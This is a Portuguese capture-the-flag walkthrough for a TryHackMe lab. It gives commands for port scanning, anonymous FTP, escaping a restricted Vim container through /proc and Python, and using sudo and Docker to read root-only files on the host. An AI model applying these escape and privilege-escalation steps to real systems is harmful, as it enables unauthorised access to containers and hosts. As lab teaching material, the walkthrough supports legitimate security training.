# Side Quest 3 — Frosteau Busy with Vim

[Abrir a sala](https://tryhackme.com/room/busyvimfrosteau). Substitua `<IP>` pelo endereço da Lab Machine e use a Kali conectada à VPN. Esta é a terceira Side Quest do Advent of Cyber 2023. A sala informa que a máquina foi atualizada após o lançamento; confirme o comportamento dos serviços na instância atual.

## Reconhecimento e primeira flag

Faça uma varredura completa e depois identifique os serviços das portas encontradas:

```bash
nmap -Pn -p- --open <IP>
nmap -Pn -sV -sC -p 22,80,8065,8075,8085,8095 <IP>
```

O FTP na porta `8075` permite autenticação `anonymous`. Liste os arquivos e baixe `flag-1-of-4.txt` e `flag-2-of-4.sh`. Leia o primeiro localmente; o segundo revela onde procurar a próxima resposta.

```bash
ftp <IP> 8075
# login: anonymous
# dentro do cliente: ls; get flag-1-of-4.txt; get flag-2-of-4.sh
cat flag-1-of-4.txt flag-2-of-4.sh
```

## Vim, ambiente restrito e segunda flag

Conecte-se à porta `8085` com `telnet`. Ela abre um Vim. O script baixado no FTP contém `echo $FLAG2`; consulte essa variável pelo comando interno do editor:

```vim
:echo $FLAG2
```

Para entender por que `:shell` falha, examine `:version`, `:echo $SHELL` e o explorador `:Ex`. O ambiente é uma visão restrita dentro de um contêiner; os diretórios usuais de executáveis não oferecem um shell funcional.

## Escape e terceira flag

O Vim possui suporte a Python 3. Use-o para procurar, via `/proc`, um processo cuja raiz exponha o `bash` do host. O PID muda a cada implantação.

```vim
:py3 import os; [print(i) for i in range(1,9999) if os.path.exists(f"/proc/{i}/root/usr/bin/bash")]
:set shell=/proc/<PID_ENCONTRADO>/root/usr/bin/bash
:shell
```

No shell obtido, acrescente os binários dessa raiz ao `PATH` e confirme o usuário. O terceiro arquivo fica na raiz do contêiner, em `/root/flag-3-of-4.txt`. Se a rota via `/proc` levar diretamente ao host, identifique o contêiner e leia o mesmo arquivo pelo Docker no host:

```bash
export PATH=/proc/<PID_ENCONTRADO>/root/usr/bin:$PATH
id
sudo docker ps
sudo docker cp <CONTAINER>:/root/flag-3-of-4.txt /tmp/flag3.txt
cat /tmp/flag3.txt
```

## Host, quarta flag e Yetikey

Se estiver no host como `ubuntu`, confira `sudo -l`. Se o shell restrito impedir o uso de `sudo`, uma chave SSH temporária do próprio laboratório pode permitir acesso direto ao host por `ssh ubuntu@<IP>`; remova a chave adicionada a `authorized_keys` ao terminar. O diretório `/root` do host contém `flag-4-of-4.txt` e `yetikey3.txt`:

```bash
sudo -l
sudo cat /root/flag-4-of-4.txt
sudo cat /root/yetikey3.txt
```

Envie as quatro flags à sala Frosteau. A chave final também é solicitada na [sala central da Side Quest](https://tryhackme.com/room/adventofcyber23sidequest).

## Referência de respostas

| Pergunta | Onde encontrar |
| --- | --- |
| Primeira flag | `flag-1-of-4.txt` pelo FTP |
| Segunda flag | variável `FLAG2` no Vim |
| Terceira flag | `/root/flag-3-of-4.txt` dentro do contêiner |
| Quarta flag | `/root/flag-4-of-4.txt` no host |
| Terceira Yetikey | `/root/yetikey3.txt` no host |
